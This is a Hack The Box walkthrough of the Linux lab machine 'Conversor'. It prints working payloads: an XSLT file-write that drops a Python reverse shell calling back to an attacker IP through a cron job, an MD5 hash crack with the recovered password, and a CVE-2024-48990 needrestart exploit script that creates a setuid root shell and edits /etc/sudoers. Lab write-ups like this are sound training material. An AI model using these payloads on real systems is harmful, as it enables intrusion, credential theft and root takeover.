---
title: "HTB Conversor: Linux Machine Writeup"
date: 2025-10-26 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, cve-2024-48990, needrestart, xslt, rce, xxe, lfi, xss, ssh, nmap, rustscan]
description: "HTB Conversor Linux machine walkthrough :  enumeration, XSLT RCE via lxml, cronjob exploitation, MD5 hash cracking, and needrestart CVE-2024-48990 privilege escalation to root."
image:
  path: /assets/img/posts/htb-conversor/cover.png
  alt: HTB Conversor cover image
---

> Machine: [Conversor](https://app.hackthebox.com/machines/Conversor) (HTB Linux)
> Notion: [Conversor](https://app.notion.com/p/297ce541ac8980eb8f70c3e60ad89043)

## Difficulty: Easy

## Enumeration

### RustScan

```text
rustscan -a conversor.htb -- -T4 -sVC
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
'-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports faster than you can say 'SYN ACK'

[~] The config file is expected at "/home/kali/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.129.10.7:22
Open 10.129.10.7:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 01:74:26:39:47:bc:6a:e2:cb:12:8b:71:84:9c:f8:5a (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJ9JqBn+xSQHg4I+jiEo+FiiRUhIRrVFyvZWz1pynUb/txOEximgV3lqjMSYxeV/9hieOFZewt/ACQbPhbR/oaE=
|   256 3a:16:90:dc:74:d8:e3:c4:51:36:e2:08:06:26:17:ee (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIR1sFcTPihpLp0OemLScFRf8nSrybmPGzOs83oKikw+
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.52
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-title: Login
|_Requested resource was /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### Website on port 80

![Conversor screenshot 1](/assets/img/posts/htb-conversor/conversor-01.png)

![Conversor screenshot 2](/assets/img/posts/htb-conversor/conversor-02.png)

![Conversor screenshot 3](/assets/img/posts/htb-conversor/conversor-03.png)

Download the Source code and Analyse it

## app.py

In application we found /convert path it is interesting features

```text
@app.route('/convert', methods=['POST'])
def convert():
    if 'user_id' not in session:
        return redirect(url_for('login'))
    xml_file = request.files['xml_file']
    xslt_file = request.files['xslt_file']
    from lxml import etree
    xml_path = os.path.join(UPLOAD_FOLDER, xml_file.filename)
    xslt_path = os.path.join(UPLOAD_FOLDER, xslt_file.filename)
    xml_file.save(xml_path)
    xslt_file.save(xslt_path)
    try:
        parser = etree.XMLParser(resolve_entities=False, no_network=True, dtd_validation=False, load_dtd=False)
        xml_tree = etree.parse(xml_path, parser)
        xslt_tree = etree.parse(xslt_path)
        transform = etree.XSLT(xslt_tree)
        result_tree = transform(xml_tree)
        result_html = str(result_tree)
        file_id = str(uuid.uuid4())
        filename = f"{file_id}.html"
        html_path = os.path.join(UPLOAD_FOLDER, filename)
        with open(html_path, "w") as f:
            f.write(result_html)
        conn = get_db()
        conn.execute("INSERT INTO files (id,user_id,filename) VALUES (?,?,?)", (file_id, session['user_id'], filename))
        conn.commit()
        conn.close()
        return redirect(url_for('index'))
    except Exception as e:
        return f"Error: {e}"
```

From this code we found that it might causes multiple vulnerabilities **LFI XXE RCE XSS**

Tried multiple payloads Most of LFI XXE are blocked , XSS is exploitable but our main focus is on RCE

## RCE

An analysis of the provided Flask application code reveals a critical Remote Code Execution (RCE) vulnerability within the `/convert` endpoint. The vulnerability stems from the way the application processes user-supplied XSLT files.

## Vulnerability Analysis

The core of the vulnerability lies in these lines of code within the `convert` function:

```text
python
    xslt_tree = etree.parse(xslt_path)
    transform = etree.XSLT(xslt_tree)
    result_tree = transform(xml_tree)
```

The application uses the `lxml` library to perform an XSLT transformation. Users can upload both an XML file and an XSLT file. While the XML parser is configured securely, the XSLT file is parsed and processed without sufficient restrictions. The `lxml` library's XSLT processor (`libxslt`) is extremely powerful and includes features that can be abused to achieve RCE if processing untrusted stylesheets.

The primary vector for RCE is the `xsl:document` element. This standard XSLT element allows a stylesheet to create new documents, which in this context means writing files to the server's filesystem. Since the application does not restrict this feature, an attacker can upload a malicious XSLT file designed to write or overwrite files on the server.

## Exploitation Path to RCE

An attacker can gain RCE by overwriting the application's own source code (`app.py`) with a version containing a backdoor.

Here is the step-by-step exploitation process:

1. **Craft a Malicious XSLT File**: The attacker creates an XSLT file that uses the `xsl:document` element. The target file (`href`) is set to `app.py`, and the content of the file is a new Flask application with a backdoor that executes system commands.
2. **Upload the Malicious File**: The attacker navigates to the application, logs in, and uses the conversion feature to upload a dummy XML file and the malicious XSLT file.
3. **Trigger the Vulnerability**: The Flask application's `/convert` route processes the files. The `etree.XSLT()` function processes the malicious stylesheet, and the `transform()` function executes it.
4. **Overwrite the Application**: The `libxslt` engine executes the `xsl:document` instruction, writing the new backdoored code to `app.py`. The location is relative to the current working directory where the application was launched.
5. **Achieve RCE**: Once `app.py` is overwritten, the attacker achieves RCE. If the server is running in debug mode, it will auto-reload, executing the new code immediately. In a production environment, the backdoor will be active after the next application restart. The attacker can then send commands to their new backdoor endpoint.

```text
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:document href="/var/www/conversor.htb/app.py" method="text">
import socket, subprocess, os
ATTACKER_IP = '10.10.16.47'
ATTACKER_PORT = 4444
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ATTACKER_IP, ATTACKER_PORT))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/bash", "-i"])
except Exception:
    pass
    </xsl:document>
  </xsl:template>
</xsl:stylesheet>
```

![Conversor screenshot 4](/assets/img/posts/htb-conversor/conversor-04.png)

Looks like we dont have permission to write on the file.

### install.md

```text
┌──(kali㉿kali)-[~/htb/Conversor]
└─$ cat install.md
To deploy Conversor, we can extract the compressed file:

"""
tar -xvf source_code.tar.gz
"""

We install flask:

"""
pip3 install flask
"""

We can run the app.py file:

"""
python3 app.py
"""

You can also run it with Apache using the app.wsgi file.

If you want to run Python scripts (for example, our server deletes all files older than 60 minutes to avoid system overload), you can add the following line to your /etc/crontab.

"""
* * * * * www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"; done
"""
```

We found a Cronjob path running every minute so rather trying to save file into `app.py`

Save file into **/var/www/conversor.htb/scripts/**

So new **Payload**

```text
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:document href="/var/www/conversor.htb/scripts/shell.py" method="text">
import socket, subprocess, os
ATTACKER_IP = '<ip>'
ATTACKER_PORT = 4444
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ATTACKER_IP, ATTACKER_PORT))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/bash", "-i"])
except Exception:
    pass
    </xsl:document>
  </xsl:template>
</xsl:stylesheet>
```

Upload the file wait for Cron to execute

## Revshell

```text
┌──(kali㉿kali)-[~/htb/Conversor]
└─$ penelope

[+] Listening for reverse shells on 0.0.0.0:4444 →  127.0.0.1 • 192.168.142.130 • 172.18.0.1 • 172.17.0.1 • 172.20.0.1 • 172.19.0.1 • 10.10.16.47
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] Got reverse shell from conversor~10.129.10.7-Linux-x86_64 😍 Assigned SessionID <1>
[+] Attempting to upgrade shell to PTY...
[+] Shell upgraded successfully using /usr/bin/python3! 💪
[+] Interacting with session [1], Shell Type: PTY, Menu key: F12
[+] Logging to /home/kali/.penelope/sessions/conversor~10.129.10.7-Linux-x86_64/2025_10_26-18_04_15-862.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@conversor:~$
```

It worked and got the rev shell!

### /etc/passwd

```text
root:x:0:0:root:/root:/bin/bash
fismathack:x:1000:1000:fismathack:/home/fismathack:/bin/bash
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
sshd:x:113:65534::/run/sshd:/usr/sbin/nologin
_laurel:x:998:998::/var/log/laurel:/bin/false
```

It shows `root` & `fismathack` as users

### /users.db

```text
www-data@conversor:~/conversor.htb/instance$ cat users.db
7tablefilesfilesCREATE TABLE files (
        id TEXT PRIMARY KEY,
        user_id INTEGER,
        filename TEXT,
        FOREIGN KEY(user_id) REFERENCES users(id)
    ))=indexsqlite_autoindex_files_1filesP++Ytablesqlite_sequencesqlite_sequenceCREATE TABLE sqlite_sequence(name,seq)tableusersusersCREATE TABLE users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE,
        password TEXT
zV'Mbob9f9d51bc70ef21ca5c14f307980a29d8.!Mfismathack5b5c3ac3a1c897c94caad48e6c71fdec
bob usersthack
RU_48ea41e6-ed35-4a84-909c-fd0405901f5748ea41e6-ed35-4a84-909c-fd0405901f57.htmlR        U_874b1eb9-cf8c-443b-9431-30a4e6096881874b1eb9-cf8c-443b-9431-30a4e6096881.htmlU_1363be8b-c6c8-4227-92cc-1367b434fb141363be8b-c6c8-4227-92cc-1367b434fb14.htmlRU_c3f1ec9b-1b2c-49d2-96a6-33aff7028391c3f1ec9b-1b2c-49d2-96a6-33aff7028391.htmlRU_f06dc183-e13f-4f4c-8389-7e414d7fe573f06dc183-e13f-4f4c-8389-7e414d7fe573.htmlRU_0facc6c2-7625-4240-9dd0-d1085335224c0facc6c2-7625-4240-9dd0-d1085335224c.htmlRU_89af2dd2-48b2-41b5-a2ba-e2c7a20b2a8b89af2dd2-48b2-41b5-a2ba-e2c7a20b2a8b.htmlRU_a10bcb29-b9c0-4b3d-99aa-c4f0e8afd4e2a10bcb29-b9c0-4b3d-99aa-c4f0e8afd4e2.htmlRU_8374be69-0931-4445-8f58-5589d27ec7d78374be69-0931-4445-8f58-5589d27ec7d7.html

g4g(U48ea41e6-ed35-4a84-909c-fd0405901f57
(U874b1eb9-cf8c-443b-9431-30a4e6096881  (U1363be8b-c6c8-4227-92cc-1367b434fb1(Uc3f1ec9b-1b2c-49d2-96a6-33aff7028391(Uf06dc183-e13f-4f4c-8389-7e414d7fe573(U0facc6c2-7625-4240-9dd0-d1085335224c(U00508ffa-82dd-4c42-9867-7dd4a6b16605(U89af2dd2-48b2-41b5-a2ba-e2c7a20b2a8b(Ua10bcb29-b9c0-4b3d-99aa-c4f0e8afd4e2'U 8374be69-0931-4445-8f58-5589d27ec7d7
```

Read the file using from system itself which is messy or download file to attacker machine and read the file

1. fismathack:5b5c3ac3a1c897c94caad48e6c71fdec

Found the user name and password hash

Which is md5 hash

## Crack the Hash

```text
┌──(kali㉿kali)-[~/htb/Conversor]
└─$ john -wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=Raw-MD5
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 128/128 AVX 4x4])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
Keepmesafeandwarm (fismathack)
1g 0:00:00:00 DONE (2025-10-26 18:16) 1.666g/s 18288Kp/s 18288Kc/s 18288KC/s Keiser01..Keepers137
Use the "--show --format=Raw-MD5" options to display all the cracked passwords reliably
Session completed.
```

### User as fismathack

```text
www-data@conversor:~/conversor.htb/instance$ su - fismathack
Password:
fismathack@conversor:~$
```

## User.txt

```text
fismathack@conversor:~$ ls -la
total 36
drwxr-x--- 5 fismathack fismathack 4096 Oct 21 05:45 .
drwxr-xr-x 3 root       root       4096 Jul 31 01:37 ..
lrwxrwxrwx 1 root       root          9 Oct 21 05:45 .bash_history -> /dev/null
-rw-r--r-- 1 fismathack fismathack  220 Jan  6  2022 .bash_logout
-rw-rw-r-- 1 fismathack fismathack 3771 Jan  6  2022 .bashrc
drwx------ 2 fismathack fismathack 4096 Oct 26 14:28 .cache
drwxrwxr-x 2 fismathack fismathack 4096 Aug 15 05:06 .local
-rw-rw-r-- 1 fismathack fismathack  807 Jan  6  2022 .profile
lrwxrwxrwx 1 root       root          9 Aug 15 04:40 .python_history -> /dev/null
lrwxrwxrwx 1 root       root          9 Jul 31 22:04 .sqlite_history -> /dev/null
drwx------ 2 fismathack fismathack 4096 Aug 15 05:06 .ssh
-rw-r----- 1 root       fismathack   33 Oct 26 14:27 user.txt
```

## Privilege Escalation

```text
fismathack@conversor:~$ sudo -l
Matching Defaults entries for fismathack on conversor:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin, use_pty

User fismathack may run the following commands on conversor:
    (ALL : ALL) NOPASSWD: /usr/sbin/needrestart
fismathack@conversor:~$ needrestart
Scanning processes...
```

### needrestart

```text
fismathack@conversor:~$ needrestart -h
Unknown option: h
Usage:

  needrestart [-vn] [-c <cfg>] [-r <mode>] [-f <fe>] [-u <ui>] [-(b|p|o)] [-klw]

    -v          be more verbose
    -q          be quiet
    -m <mode>   set detail level
        e       (e)asy mode
        a       (a)dvanced mode
    -n          set default answer to 'no'
    -c <cfg>    config filename
    -r <mode>   set restart mode
        l       (l)ist only
        i       (i)nteractive restart
        a       (a)utomatically restart
    -b          enable batch mode
    -p          enable nagios plugin mode
    -o          enable OpenMetrics output mode, implies batch mode, cannot be used simultaneously with -p
    -f <fe>     override debconf frontend (DEBIAN_FRONTEND, debconf(7))
    -t <seconds> tolerate interpreter process start times within this value
    -u <ui>     use preferred UI package (-u ? shows available packages)

  By using the following options only the specified checks are performed:
    -k          check for obsolete kernel
    -l          check for obsolete libraries
    -w          check for obsolete CPU microcode

    --help      show help
    --version   show version information

fismathack@conversor:~$ needrestart --version

needrestart 3.7 - Restart daemons after library updates.

Authors:
  Thomas Liske <thomas@fiasko-nw.net>

Copyright Holder:
  2013 - 2022 (C) Thomas Liske [http://fiasko-nw.net/~thomas/]

Upstream:
  https://github.com/liske/needrestart

This program is free software; you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation; either version 2 of the License, or
(at your option) any later version.

fismathack@conversor:~$
```

`needrestart 3.7` found a version

The application is vulnerable to **[CVE-2024-48990](https://github.com/pentestfunctions/CVE-2024-48990-PoC-Testing)**

We need 2 session to work the CVE, one for trigger and one for capture, so create another session through rev shell

### No gcc Found

```text
fismathack@conversor:$ clang
Command 'clang' not found, did you mean:
  command 'clang' from deb clang (1:14.0-55~exp2)
  command 'clog' from deb clog (1.3.0-1build1)
Try: apt install <deb name>
fismathack@conversor:$ gcc
Command 'gcc' not found, but can be installed with:
apt install gcc
Please ask your administrator.
fismathack@conversor:$ clang
Command 'clang' not found, but can be installed with:
apt install clang
Please ask your administrator.
```

While searching found out that compiler is there

```text
-rwxr-xr-x  1 root root       27344 Mar 17  2025  x86_64-linux-gnu-addr2line
-rwxr-xr-x  1 root root       55792 Mar 17  2025  x86_64-linux-gnu-ar
-rwxr-xr-x  1 root root      467352 Mar 17  2025  x86_64-linux-gnu-as
-rwxr-xr-x  1 root root       22800 Mar 17  2025  x86_64-linux-gnu-c++filt
-rwxr-xr-x  1 root root      928584 Apr 22  2025  x86_64-linux-gnu-cpp-11
-rwxr-xr-x  1 root root      1904000 Mar 17  2025  x86_64-linux-gnu-dwp
-rwxr-xr-x  1 root root       35552 Mar 17  2025  x86_64-linux-gnu-elfedit
-rwxr-xr-x  1 root root      928584 Apr 22  2025  x86_64-linux-gnu-gcc-11
-rwxr-xr-x  1 root root       27176 Apr 22  2025  x86_64-linux-gnu-gcc-ar-11
-rwxr-xr-x  1 root root       27176 Apr 22  2025  x86_64-linux-gnu-gcc-nm-11
-rwxr-xr-x  1 root root       27176 Apr 22  2025  x86_64-linux-gnu-gcc-ranlib-11
-rwxr-xr-x  1 root root      409608 Apr 22  2025  x86_64-linux-gnu-gcov-11
-rwxr-xr-x  1 root root       27176 Apr 22  2025  x86_64-linux-gnu-gcov-dump-11
-rwxr-xr-x  1 root root       27176 Apr 22  2025  x86_64-linux-gnu-gcov-tool-11
```

`x86_64-linux-gnu-gcc-11` what we need, so that we need to edit the payload replace gcc with this new one

## Updated Script with new path

```text
#!/bin/bash
set -e
cd /tmp
mkdir -p malicious/importlib

# Create and compile the malicious library
cat << 'EOF' > /tmp/malicious/lib.c
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>

static void a() __attribute__((constructor));

void a() {
    if(geteuid() == 0) {  // Only execute if we're running with root privileges
        setuid(0);
        setgid(0);
        const char *shell = "cp /bin/sh /tmp/poc; "
                            "chmod u+s /tmp/poc; "
                            "grep -qxF 'ALL ALL=NOPASSWD: /tmp/poc' /etc/sudoers || "
                            "echo 'ALL ALL=NOPASSWD: /tmp/poc' | tee -a /etc/sudoers > /dev/null &";
        system(shell);
    }
}
EOF

x86_64-linux-gnu-gcc-11 -shared -fPIC -o "/tmp/malicious/importlib/__init__.so" /tmp/malicious/lib.c

# Minimal Python script to trigger import
cat << 'EOF' > /tmp/malicious/e.py
import time
while True:
    try:
        import importlib
    except:
        pass
    if __import__("os").path.exists("/tmp/poc"):
        print("Got shell!, delete traces in /tmp/poc, /tmp/malicious")
        __import__("os").system("sudo /tmp/poc -p")
        break
    time.sleep(1)
EOF

cd /tmp/malicious; PYTHONPATH="$PWD" python3 e.py 2>/dev/null
```

### Session 1 trigger

```text
fismathack@conversor:~$ sudo needrestart -r a
Scanning processes...
Scanning linux images...

Running kernel seems to be up-to-date.

No services need to be restarted.

No containers need to be restarted.

No user sessions are running outdated binaries.

No VM guests are running outdated hypervisor (qemu) binaries on this host.
fismathack@conversor:~$
```

### Session 2 capture it and run the payload

```text
fismathack@conversor:~$ nano script.py
fismathack@conversor:~$ chmod +x script.sh
fismathack@conversor:~$ ./script.sh
Got shell!, delete traces in /tmp/poc, /tmp/malicious
id
uid=0(root) gid=0(root) groups=0(root)
```

PWNED!